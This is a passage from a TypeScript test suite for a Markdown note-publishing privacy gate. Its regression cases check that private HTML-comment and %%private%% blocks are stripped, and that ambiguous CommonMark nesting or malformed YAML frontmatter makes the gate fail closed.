			// R77A1P1-3: valid unpropertied alias keys in nested block mappings allowed; compact `*a: b` and propertied alias keys rejected
			expect(
				evaluatePrivacyGate('n.md', '---\nbase: &a k\nmap:\n  *a : b\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);
			for (const badAliasKey of [
				'---\nbase: &a k\nmap:\n  *a: b\npublish: true\n---\nbody',
				'---\nbase: &a k\nmap:\n  &x *a : b\npublish: true\n---\nbody',
				'---\nbase: &a k\nmap:\n  !t *a : b\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badAliasKey, publishGate).allowed).toBe(false);
			}

			// R77A1P3a1-1: multiline split HTML private markers (including blockquote-prefixed & unclosed) fail closed; normal single-line strips
			for (const splitHtmlPrivate of [
				'<!--\ngitweave:private\n-->\nSECRET\n<!--\n/gitweave:private\n-->',
				'<!--\ngitweave:private\n-->\nSECRET',
				'> <!--\n> gitweave:private\n> -->\n> SECRET\n> <!--\n> /gitweave:private\n> -->',
				'<!-- gitweave:private\n-->\nSECRET\n<!-- /gitweave:private -->',
			]) {
				expect(evaluatePrivacyGate('n.md', splitHtmlPrivate, gate).allowed).toBe(false);
			}
			const normalSingleLineHtml = evaluatePrivacyGate(
				'n.md',
				'pub\n<!-- gitweave:private -->\nSECRET\n<!-- /gitweave:private -->\nend',
				gate,
			);
			expect(normalSingleLineHtml.allowed).toBe(true);
			expect(normalSingleLineHtml.strippedBlockCount).toBe(1);
			expect(normalSingleLineHtml.transformedContent).not.toContain('SECRET');

			// R77A1P3a2-1: blank line outside blockquote ends quoted type 1-5 HTML block in source tracker
			const quotedPreThenBlank = [
				'> <pre>',
				'',
				'> text %%private secret',
				'> 2. ```',
				'>    end %% public',
			].join('\n');
			const quotedHelloThenBlank = [
				'> hello',
				'',
				'> text %%private secret',
				'> 2. ```',
				'>    end %% public',
			].join('\n');
			const quotedPreRes = evaluatePrivacyGate('n.md', quotedPreThenBlank, gate);
			const quotedHelloRes = evaluatePrivacyGate('n.md', quotedHelloThenBlank, gate);
			expect(quotedPreRes.allowed).toBe(quotedHelloRes.allowed);
			expect(quotedPreRes.strippedBlockCount).toBe(quotedHelloRes.strippedBlockCount);
			// Quoted blank `>` continues quoted `<pre>`, and unquoted `<pre>` stays open across blank line
			const quotedPreStillOpen = [
				'> <pre>',
				'>',
				'> <!-- gitweave:private -->',
				'> secret',
				'> <!-- /gitweave:private -->',
				'> </pre>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', quotedPreStillOpen, gate).allowed).toBe(true);
			const unquotedPreStillOpen = [
				'<pre>',
				'',
				'<!-- gitweave:private -->',
				'secret',
				'<!-- /gitweave:private -->',
				'</pre>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', unquotedPreStillOpen, gate).allowed).toBe(true);

			// 77A1P4-1: outer HTML block inside list/footnote exits when shallower enclosing list/footnote ends
			const outerHtmlListExitFence = [
				'- > <div>',
				'> ```md',
				'> %%private',
				'> example',
				'> %%',
				'> ```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', outerHtmlListExitFence, gate).allowed).toBe(false);
			const outerHtmlFootnoteExitFence = [
				'[^1]: > <div>',
				'> ```md',
				'> %%private',
				'> example',
				'> %%',
				'> ```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', outerHtmlFootnoteExitFence, gate).allowed).toBe(false);

			// 75A1P3b-1 footnote control: wide footnote HTML close with tail preserves valid continuation and blocks over-indented code
			const validFootnoteCloseTail = [
				'[^1]: item',
				'',
				'    <!-- gitweave:private -->',
				'    secret',
				'    <!-- /gitweave:private --> tail',
				'    more',
			].join('\n');
			const validFootnoteCloseRes = evaluatePrivacyGate('n.md', validFootnoteCloseTail, gate);
			expect(validFootnoteCloseRes.allowed).toBe(true);
			expect(validFootnoteCloseRes.strippedBlockCount).toBe(1);
			expect(validFootnoteCloseRes.transformedContent).not.toContain('secret');

			// 77A1P5-1 & 77A1P5-3: case-insensitive `exclude` value blocks note regardless of casing
			for (const excludeCase of [
				'---\nsync: Exclude\n---\nbody',
				'---\nsync: EXCLUDE\n---\nbody',
				'---\nsync: exclude\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', excludeCase, gate).allowed).toBe(false);
			}

			// 77A1P5-2: duplicate `publish` keys only block when `requirePublishFrontmatter` is enabled (or `excludeKey === 'publish'`)
			const dupPublishMd = '---\npublish: true\npublish: true\n---\nbody';
			expect(evaluatePrivacyGate('n.md', dupPublishMd, gate).allowed).toBe(true);
			expect(evaluatePrivacyGate('n.md', dupPublishMd, publishGate).allowed).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', dupPublishMd, { ...gate, excludeFrontmatterKey: 'publish' }).allowed,
			).toBe(false);

			// Round 78A1 regressions + controls
			// R78A1P1-1: valid single-line flow-collection keys in nested block mappings allowed; compact `:b` or trailing tokens rejected
			for (const validFlowKey of [
				'---\nmap:\n  [a]: b\npublish: true\n---\nbody',
				'---\nmap:\n  {x: 1}: b\npublish: true\n---\nbody',
				'---\nmap:\n  - [a]: b\npublish: true\n---\nbody',
				'---\nmap:\n  [don\'t]: b\npublish: true\n---\nbody',
				'---\nmap:\n  ["a]: b"]: c\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', validFlowKey, publishGate).allowed).toBe(true);
			}
			for (const badFlowKey of [
				'---\nmap:\n  [a]:b\npublish: true\n---\nbody',
				'---\nmap:\n  [a] b\npublish: true\n---\nbody',
				'---\nmap:\n  [a}: b\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badFlowKey, publishGate).allowed).toBe(false);
			}

			// 78A1P3a1-1: private HTML-block look-ahead respects stored shallower container frames
			const lookAheadListExitHtml = [
				'%%private',
				'',
				'- > <div>',
				'  > x %%',
				'> public `code`',
			].join('\n');
			const lookAheadListExitRes = evaluatePrivacyGate('n.md', lookAheadListExitHtml, gate);
			expect(lookAheadListExitRes.allowed).toBe(true);
			expect(lookAheadListExitRes.strippedBlockCount).toBe(1);

			// 78A1P3a1-2: list-stack pruning & peekActiveListIndent drop inner frames when outer list exits
			const prunedNestedListFence = [
				'%%private',
				'',
				'- > - a',
				'>',
				'>   ```',
				'> code',
				'>   ```',
				'%%',
				'public',
			].join('\n');
			const prunedNestedListRes = evaluatePrivacyGate('n.md', prunedNestedListFence, gate);
			expect(prunedNestedListRes.allowed).toBe(true);
			expect(prunedNestedListRes.strippedBlockCount).toBe(1);
			expect(prunedNestedListRes.transformedContent).not.toContain('code');

			const prunedNestedListNoBlank = [
				'%%private',
				'',
				'- > - a',
				'>   ```',
				'> code',
				'>   ```',
				'%%',
				'public',
			].join('\n');
			const prunedNestedListNoBlankRes = evaluatePrivacyGate('n.md', prunedNestedListNoBlank, gate);
			expect(prunedNestedListNoBlankRes.allowed).toBe(true);
			expect(prunedNestedListNoBlankRes.strippedBlockCount).toBe(1);

			// R78A1P3a2-1: GFM table state exits when shallower list or footnote ends (preventing backtick swallow leak)
			const tableListExitLeak = [
				'- > | a | b |',
				'  > | - | - |',
				'> text <!-- gitweave:private --> secret `x',
				'> y <!-- /gitweave:private --> z ` public',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', tableListExitLeak, gate).allowed).toBe(false);
			const tableFootnoteExitLeak = [
				'[^1]: > | a | b |',
				'    > | - | - |',
				'> text <!-- gitweave:private --> secret `x',
				'> y <!-- /gitweave:private --> z ` public',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', tableFootnoteExitLeak, gate).allowed).toBe(false);
			// Control: table continuing cleanly inside its list item still strips normal private block
			const tableInsideListControl = [
				'- > | a | b |',
				'  > | - | - |',
				'  > | c | <!-- gitweave:private -->secret<!-- /gitweave:private --> |',
			].join('\n');
			const tableInsideListControlRes = evaluatePrivacyGate('n.md', tableInsideListControl, gate);
			expect(tableInsideListControlRes.allowed).toBe(true);
			expect(tableInsideListControlRes.strippedBlockCount).toBe(1);
			expect(tableInsideListControlRes.transformedContent).not.toContain('secret');

			// 78A1P4-1: private inner fence exits when shallower enclosing list/footnote ends (blocks fence-flip leak)
			const privateFenceListExitLeak = [
				'%%private',
				'',
				'- > ```',
				'> ```',
				'> %%',
				'> SECRET',
				'> %%private',
				'> ```',
				'> ```',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privateFenceListExitLeak, gate).allowed).toBe(false);

			// 78A1P4-2: outer fence exits when shallower enclosing list/footnote ends (fails closed instead of stripping literal code)
			const outerFenceListExitSample = [
				'- > ```',
				'> ```',
				'> %%private',
				'> example',
				'> %%',
				'> ```',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', outerFenceListExitSample, gate).allowed).toBe(false);

			// 78A1P5-1: ended type 1-5 private HTML block is not carried past private close into sourceHtmlBlockType
			const endedType1CarryLeak = [
				'%%private',
				'<pre>',
				'x',
				'</pre> %%',
				'',
				'para text',
				'%%private',
				'    doc `a',
				'    b %% c` SECRET `%% d` e',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', endedType1CarryLeak, gate).allowed).toBe(false);
			const endedType1CarryControl = [
				'para text',
				'%%private',
				'    doc `a',
				'    b %% c` SECRET `%% d` e',
				'%%',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', endedType1CarryControl, gate).allowed).toBe(false);

			// 78A1P5-2: exclusion reason reflects actual frontmatter value
			const excludeUpperRes = evaluatePrivacyGate('n.md', '---\nsync: Exclude\n---\nbody', gate);
			expect(excludeUpperRes.allowed).toBe(false);
			expect(excludeUpperRes.reason).toBe('Excluded by frontmatter "sync: Exclude"');

			// Round 79A1 regressions + controls
			// R79A1P1-1: quotes inside plain scalars inside nested flow keys allowed; tagged quoted flow key control allowed
			for (const validPlainQuoteFlowKey of [
				'---\nmap:\n  [rock \'n roll]: b\npublish: true\n---\nbody',
				'---\nmap:\n  [5 "x]: b\npublish: true\n---\nbody',
				'---\nmap:\n  {x:\'a}: b\npublish: true\n---\nbody',
				'---\nmap:\n  [!t \'a]\']: b\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', validPlainQuoteFlowKey, publishGate).allowed).toBe(true);
			}

			// R79A1P1-2: standalone tag or anchor line before a same-column sequence in nested maps allowed
			for (const validNestedPropSeq of [
				'---\nmap:\n  k:\n    !!seq\n  - a\npublish: true\n---\nbody',
				'---\nmap:\n  k:\n    &x\n  - a\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', validNestedPropSeq, publishGate).allowed).toBe(true);
			}

			// 79A1P2-1: cross-depth footnote <-> list container exits (both directions + valid continuation control)
			const exitedFootnoteNestedList = [
				'%%private',
				'',
				'[^1]: > - a',
				'>',
				'>   ```',
				'> code',
				'>   ```',
				'%%',
				'public',
			].join('\n');
			const exitedFootnoteNestedListRes = evaluatePrivacyGate('n.md', exitedFootnoteNestedList, gate);
			expect(exitedFootnoteNestedListRes.allowed).toBe(true);
			expect(exitedFootnoteNestedListRes.strippedBlockCount).toBe(1);
			expect(exitedFootnoteNestedListRes.transformedContent).not.toContain('code');

			const exitedListNestedFootnote = [
				'- > [^1]: x',
				'>',
				'>     ```',
				'> <!-- gitweave:private -->',
				'> secret',
				'> <!-- /gitweave:private -->',
				'>     ```',
			].join('\n');
			// After exiting the outer list, line 3 `>     ``` ` is indented code in a new blockquote, NOT an opening fence, so lines 4-6 are a real private block or fail closed safely without misclassifying as a fenced code block
			const exitedListNestedFootnoteRes = evaluatePrivacyGate('n.md', exitedListNestedFootnote, gate);
			expect(exitedListNestedFootnoteRes.transformedContent).not.toContain('secret');

			const continuedFootnoteNestedList = [
				'%%private',
				'',
				'[^1]: > - a',
				'    >   text',
				'%%',
				'public',
			].join('\n');
			const continuedFootnoteRes = evaluatePrivacyGate('n.md', continuedFootnoteNestedList, gate);
			expect(continuedFootnoteRes.allowed).toBe(true);
			expect(continuedFootnoteRes.strippedBlockCount).toBe(1);

			const continuedListNestedListFence = [
				'%%private',
				'',
				'- > - a',
				'  >   ```',
				'  >   code',
				'  >   ```',
				'%%',
				'public',
			].join('\n');
			const continuedListFenceRes = evaluatePrivacyGate('n.md', continuedListNestedListFence, gate);
			expect(continuedListFenceRes.allowed).toBe(true);
			expect(continuedListFenceRes.strippedBlockCount).toBe(1);

			// 4-space pre-`>` fence inside a footnote intentionally fails closed (CommonMark vs Obsidian footnote divergence)
			const footnotePreQuoteFence = [
				'%%private',
				'',
				'[^1]: > - a',
				'    >   ```',
				'    >   code',
				'    >   ```',
				'%%',
				'public',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', footnotePreQuoteFence, gate).allowed).toBe(false);

			// 79A1P3a1-1: HTML-block text with backtick before close is not re-parsed as paragraph text after clean exit
			const htmlBlockListExitBacktick = [
				'%%private',
				'',
				'- <div>',
				'  a ` b %%',
				'tail `code`',
			].join('\n');
			const htmlBlockListExitRes = evaluatePrivacyGate('n.md', htmlBlockListExitBacktick, gate);
			expect(htmlBlockListExitRes.allowed).toBe(true);
			expect(htmlBlockListExitRes.strippedBlockCount).toBe(1);
			expect(htmlBlockListExitRes.transformedContent).toContain('tail `code`');

			const htmlBlockType1ExitBacktick = [
				'%%private',
				'',
				'<pre>',
				'a ` b</pre> %%',
				'tail `code`',
			].join('\n');
			const htmlBlockType1ExitRes = evaluatePrivacyGate('n.md', htmlBlockType1ExitBacktick, gate);
			expect(htmlBlockType1ExitRes.allowed).toBe(true);
			expect(htmlBlockType1ExitRes.strippedBlockCount).toBe(1);
			expect(htmlBlockType1ExitRes.transformedContent).toContain('tail `code`');

			// Control: backtick line staying inside the still-open `<div>` block must still fail closed
			const htmlBlockStillOpenBacktick = [
				'%%private',
				'',
				'- <div>',
				'  a ` b %%',
				'  still `inside`',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', htmlBlockStillOpenBacktick, gate).allowed).toBe(false);

			// 79A1P4-1: source tracker `outerFenceContinues` respects `outerFenceFrames` on shallower list exit
			const outerFenceExitToFootnote = [
				'- > foo',
				'  > ```',
				'  > code',
				'> [^1]: note',
				'>     more <!-- gitweave:private -->x<!-- /gitweave:private --> end',
			].join('\n');
			const outerFenceExitRes = evaluatePrivacyGate('n.md', outerFenceExitToFootnote, gate);
			expect(outerFenceExitRes.allowed).toBe(true);
			expect(outerFenceExitRes.strippedBlockCount).toBe(1);
			expect(outerFenceExitRes.transformedContent).toContain('more  end');
			const outerFenceExitControl = [
				'> [^1]: note',
				'>     more <!-- gitweave:private -->x<!-- /gitweave:private --> end',
			].join('\n');
			const outerFenceExitControlRes = evaluatePrivacyGate('n.md', outerFenceExitControl, gate);
			expect(outerFenceExitControlRes.allowed).toBe(true);
			expect(outerFenceExitControlRes.strippedBlockCount).toBe(1);

			// Round 80A1 regressions + controls
			// R80A1P1-1: nested `: value` without preceding `?` rejected; paired `? a` / `? - a` / `? k: 1` with `: b` allowed
			for (const badColonNoQ of [
				'---\nmeta:\n  a: 1\n  : b\npublish: true\n---\nbody',
				'---\nmeta:\n  k:\n  : b\npublish: true\n---\nbody',
				'---\nmeta:\n  ? a\n  : 1\n  : 2\npublish: true\n---\nbody',
				'---\nmeta:\n  k:\n    sub: 1\n  : b\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badColonNoQ, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\nmeta:\n  ? a\n  : b\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\nmeta:\n  ? - a\n  : b\nm2:\n  ? k: 1\n  : b\npublish: true\n---\nbody',
					publishGate,
				).allowed,
			).toBe(true);

			// R80A1P1-2: valid root plain-scalar continuation starting with `- ` allowed; gate keys and `- key: val` still protected
			expect(
				evaluatePrivacyGate('n.md', '---\nnote: foo\n  - bar\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: true\n  - bar\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\nnote: foo\n  - private: true\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);

			// 80A1P2-1: canLineOpenFenceInContext uses enclosing container indent inside paragraphs (Modes A & B + controls)
			const lazyDashFenceModeA = [
				'100. a',
				'    - ~~~',
				'',
				'      %%private',
				'      secret',
				'      %%',
				'',
				'after',
			].join('\n');
			const lazyDashFenceModeARes = evaluatePrivacyGate('n.md', lazyDashFenceModeA, gate);
			expect(lazyDashFenceModeARes.allowed).toBe(true);
			expect(lazyDashFenceModeARes.strippedBlockCount).toBe(1);
			expect(lazyDashFenceModeARes.transformedContent).not.toContain('secret');

			const quoteExitListFenceModeB = [
				'- > a',
				'    - ~~~',
				'      %%private example %%',
				'      ~~~',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', quoteExitListFenceModeB, gate).allowed).toBe(false);

			const footnoteQuoteExitFenceModeB = [
				'[^1]: > a',
				'    - ~~~',
				'      %%private example %%',
				'      ~~~',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', footnoteQuoteExitFenceModeB, gate).allowed).toBe(false);

			const nestedItemFenceControl = [
				'- x',
				'  100. a',
				'     - ~~~',
				'       %%private example %%',
				'       ~~~',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', nestedItemFenceControl, gate).allowed).toBe(false);

			// 80A1P4-1: nested footnote definitions with private markers fail closed; sibling footnotes stay allowed
			const nestedFootnoteHtmlTickLeak = [
				'[^1]: note',
				'',
				'    [^2]: inner',
				'',
				'    <div>',
				'    `<!-- gitweave:private -->` secret',
				'    </div>',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', nestedFootnoteHtmlTickLeak, gate).allowed).toBe(false);

			const siblingFootnoteControl = [
				'[^1]: a',
				'',
				'[^2]: b',
				'',
				'<!-- gitweave:private -->secret<!-- /gitweave:private -->',
				'public',
			].join('\n');
			const siblingFootnoteRes = evaluatePrivacyGate('n.md', siblingFootnoteControl, gate);
			expect(siblingFootnoteRes.allowed).toBe(true);
			expect(siblingFootnoteRes.strippedBlockCount).toBe(1);
			expect(siblingFootnoteRes.transformedContent).not.toContain('secret');

			// 80A1P5-1: private paragraph interruption computed before footnote/list prune blocks code-span close leak
			const privateFootnotePruneLeak = [
				'<!-- gitweave:private -->',
				'- > [^1]: x',
				'> foo ` <!-- /gitweave:private --> bar',
				'> 2. baz ` SECRET',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privateFootnotePruneLeak, gate).allowed).toBe(false);

			const privateFootnotePruneControl = [
				'<!-- gitweave:private -->',
				'- > x',
				'> foo ` <!-- /gitweave:private --> bar',
				'> 2. baz ` SECRET',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', privateFootnotePruneControl, gate).allowed).toBe(false);

			// Round 81A1 regressions + controls
			// R81A1P1-1: column-0 YAML document markers with inline content rejected; indented `---` keys/block lines allowed
			for (const badDocMarker of [
				'---\ntitle: x\n--- private: true\npublish: true\n---\nbody',
				'---\ntitle: x\n... private: true\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badDocMarker, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\n --- b: c\n publish: true\n---\nbody', publishGate).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate('n.md', '---\ndesc: |\n  --- inside block\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);

			// R81A1P1-2: `\U` escape above U+10FFFF rejected; valid `\U0010FFFF` allowed
			for (const badUnicodeEscape of [
				'---\nnote: "\\UFFFFFFFF"\npublish: true\n---\nbody',
				'---\nnote: "\\U00110000"\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badUnicodeEscape, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\nnote: "\\U0010FFFF"\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);

			// 81A1P2-1: indented-code `    > ~~~` and `    - > ~~~` never open false fences; nested `- a\n\n    - > ~~~` pushes frame cleanly
			for (const indentedQuoteFenceLeak of [
				['    > ~~~', '> a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['    - > ~~~', '> a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['- a', '', '    - > ~~~', '  > a ` b', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', indentedQuoteFenceLeak, gate);
				expect(res.transformedContent).not.toContain('SECRET');
			}
			const validPrivateAfterIndentedQuoteFence = [
				'    > ~~~',
				'> %%private',
				'> secret',
				'> %%',
			].join('\n');
			const validPrivateAfterIndentedRes = evaluatePrivacyGate('n.md', validPrivateAfterIndentedQuoteFence, gate);
			expect(validPrivateAfterIndentedRes.allowed).toBe(true);
			expect(validPrivateAfterIndentedRes.strippedBlockCount).toBe(1);
			expect(validPrivateAfterIndentedRes.transformedContent).not.toContain('secret');
			// Controls: real container-indented fences inside list/footnote still fail closed when containing private markers
			for (const realContainerQuoteFence of [
				['- a', '', '    > ~~~', '    > %%private', '    > sample', '    > %%', '    > ~~~'].join('\n'),
				['[^1]: a', '', '    > ~~~', '    > %%private', '    > sample', '    > %%', '    > ~~~'].join('\n'),
				['- a', '    - > ~~~', '      > %%private', '      > sample', '      > %%', '      > ~~~'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', realContainerQuoteFence, gate).allowed).toBe(false);
			}

			// 81A1P3-1 / 81A1P4-1: same-line nested footnote definitions fail closed (direct, list-nested, quote-nested)
			for (const sameLineNestedFn of [
				['[^1]: [^2]: inner', '', '        <div>', '        `<!-- gitweave:private -->` secret', '        </div>'].join('\n'),
				['[^1]: - [^2]: inner', '', '          <div>', '          `<!-- gitweave:private -->` secret', '          </div>'].join('\n'),
				['[^1]: > [^2]: inner', '', '    >     <div>', '    >     `<!-- gitweave:private -->` secret', '    >     </div>'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', sameLineNestedFn, gate).allowed).toBe(false);
			}

			// Round 82A1 regressions + controls
			// 82A1P2 / 82A1P3a1: inline list+quote overflow never opens false fences; nested-list multi-quote real fences still open & close; blank-rest inline overflow preserves outer list frame
			for (const inlineQuoteOverflowLeak of [
				['- >     > ~~~', '  > > a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['> - >     > ~~~', '>   > > a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['- >     - > ~~~', '  > > a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['- >     > - b', '  > > a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['1. a', '', '    - > > ~~~', '      > > x', '      > > ~~~', '      > > a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['- >     >', '    ~~~', '    x', '  ~~~', '  a ` b', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', inlineQuoteOverflowLeak, gate);
				expect(res.allowed).toBe(true);
				expect(res.strippedBlockCount).toBe(1);
				expect(res.transformedContent).not.toContain('SECRET');
			}
			// Controls: real nested-list multi-quote fence opens (fails closed on embedded private syntax, allows plain fenced code)
			for (const nestedListMultiQuotePrivate of [
				['- a', '    - > > ~~~', '      > > %%private', '      > > sample', '      > > %%', '      > > ~~~'].join('\n'),
				['- a', '    - > > ~~~', '      > > `%%private` LIT `%%`', '      > > ~~~'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', nestedListMultiQuotePrivate, gate).allowed).toBe(false);
			}
			const nestedListMultiQuoteClean = [
				'- a',
				'    - > > ~~~',
				'      > > plain fenced code',
				'      > > ~~~',
			].join('\n');
			const nestedListMultiQuoteCleanRes = evaluatePrivacyGate('n.md', nestedListMultiQuoteClean, gate);
			expect(nestedListMultiQuoteCleanRes.allowed).toBe(true);
			expect(nestedListMultiQuoteCleanRes.strippedBlockCount).toBe(0);
			expect(nestedListMultiQuoteCleanRes.transformedContent).toContain('plain fenced code');

			// Round 83A1 regressions + controls
			// R83A1P1-1: YAML 1.2 tab after required space indent accepted for scalar/flow/quoted values, rejected for tab-indented block collections
			for (const validTabAfterSpaceScalar of [
				'---\nsummary:\n  \tfoo\npublish: true\n---\nbody',
				'---\ntags:\n  \t[a, b]\npublish: true\n---\nbody',
				'---\nk:\n  \t"x"\npublish: true\n---\nbody',
				'---\na:\n  b:\n    \tfoo\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', validTabAfterSpaceScalar, publishGate).allowed).toBe(true);
			}
			for (const badTabIndentedBlock of [
				'---\nmeta:\n  \t- a\npublish: true\n---\nbody',
				'---\nmeta:\n  \ta: b\npublish: true\n---\nbody',
				'---\na:\n  b:\n  \tfoo\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badTabIndentedBlock, publishGate).allowed).toBe(false);
			}

			// 83A1P2-1: inline-overflow list item still interrupts a preceding paragraph (root and quoted)
			for (const inlineOverflowInterruptLeak of [
				['a ` b', '- >     > c', '  d ` e', '===', '`%%private` SECRET `%%`'].join('\n'),
				['> a ` b', '> - >     > c', '>   d ` e', '> ===', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', inlineOverflowInterruptLeak, gate);
				expect(res.allowed).toBe(true);
				expect(res.strippedBlockCount).toBe(1);
				expect(res.transformedContent).not.toContain('SECRET');
			}

			// 83A1P3-1 / 83A1P3a2-1 / 83A1P3b-1 & 83A1P3b-2: list item starting with empty blockquote is non-empty with real indent; footnote frame loops preserve pre-overflow frames
			for (const emptyQuoteListPrivateLeak of [
				['<!-- gitweave:private -->', '', '-   >', '      ~~~', '        ~~~', '    <!-- /gitweave:private -->', '    secret'].join('\n'),
				['<!-- gitweave:private -->', '', '- >', '', '    ~~~', '      ~~~', '  <!-- /gitweave:private -->', '  secret'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', emptyQuoteListPrivateLeak, gate).allowed).toBe(false);
			}
			for (const emptyQuoteListOuterCase of [
				['- >', '', '    a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['-   >', '      a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['[^1]: - >', '', '        a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['> 1. >', '>', '>     ~~~', '>     x', '>    ~~~', '>    a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['> 1.   >', '>        ~~~', '>        x', '>      ~~~', '>      a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['[^1]: - >     >', '        ~~~', '        x', '      ~~~', '      a ` b', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', emptyQuoteListOuterCase, gate);
				expect(res.allowed).toBe(true);
				expect(res.strippedBlockCount).toBe(1);
				expect(res.transformedContent).not.toContain('SECRET');
			}

			// 83A1P3-2 (+ outer/HTML counterparts): quote-overflow indented code never opens a fake paragraph or HTML block
			for (const quoteOverflowPrivateFakePara of [
				['<!-- gitweave:private -->', '', '>     > foo', '> > 2. ~~~', '> >', '> >    <!-- /gitweave:private -->', '> >    secret'].join('\n'),
				['<!-- gitweave:private -->', '', '- >     > foo', '  > > 2. ~~~', '  > >', '  > >    <!-- /gitweave:private -->', '  > >    secret'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', quoteOverflowPrivateFakePara, gate).allowed).toBe(false);
			}
			for (const quoteOverflowOuterFakeParaOrHtml of [
				['>     > foo', '> > 2. ~~~', '> >    x', '> >    ~~~', '> > a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['- >     > foo', '  > > 2. ~~~', '  > >    x', '  > >    ~~~', '  > > a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['>     > <div>', '> > a ` b', '`%%private` SECRET `%%`'].join('\n'),
				['- >     > <div>', '  > > a ` b', '`%%private` SECRET `%%`'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', quoteOverflowOuterFakeParaOrHtml, gate);
				expect(res.allowed).toBe(true);
				expect(res.strippedBlockCount).toBe(1);
				expect(res.transformedContent).not.toContain('SECRET');
			}

			// Round 84A1 regressions + controls
			// 84A1P2-1: over-indented list content / root-indented list markers outside paragraphs are indented code, not fences
			for (const overIndentedListCode of [
				['-     ~~~', '      %%private x%%'].join('\n'),
				['    - ~~~', '      %%private x%%'].join('\n'),
			]) {
				const res = evaluatePrivacyGate('n.md', overIndentedListCode, gate);
				expect(res.allowed).toBe(true);
				expect(res.strippedBlockCount).toBe(1);
				expect(res.transformedContent).not.toContain('x');
			}
			for (const realListFenceControl of [
				['- ~~~', '  %%private x%%', '  ~~~'].join('\n'),
				['- a', '', '    - ~~~', '      %%private x%%', '      ~~~'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', realListFenceControl, gate).allowed).toBe(false);
			}

			// 84A1P3-1: quote-overflow line prunes stale quoted list/footnote frames and exits open quoted fences
			for (const quoteOverflowPrunePrivate of [
				['<!-- gitweave:private -->', '', '> - # h', '    >   foo', '>   ~~~', '>      ~~~', '>   <!-- /gitweave:private -->', '>   secret'].join('\n'),
				['<!-- gitweave:private -->', '', '> > - # h', '>     >   foo', '> >   ~~~', '> >      ~~~', '> >   <!-- /gitweave:private -->', '> >   secret'].join('\n'),
			]) {
				expect(evaluatePrivacyGate('n.md', quoteOverflowPrunePrivate, gate).allowed).toBe(false);
			}
			const quoteFenceOverflowExit = ['> ~~~', '> x', '    >   foo', '> a ` b', '`%%private` SECRET `%%`'].join('\n');
			const quoteFenceOverflowExitRes = evaluatePrivacyGate('n.md', quoteFenceOverflowExit, gate);
			expect(quoteFenceOverflowExitRes.allowed).toBe(true);
			expect(quoteFenceOverflowExitRes.strippedBlockCount).toBe(1);
			expect(quoteFenceOverflowExitRes.transformedContent).not.toContain('SECRET');

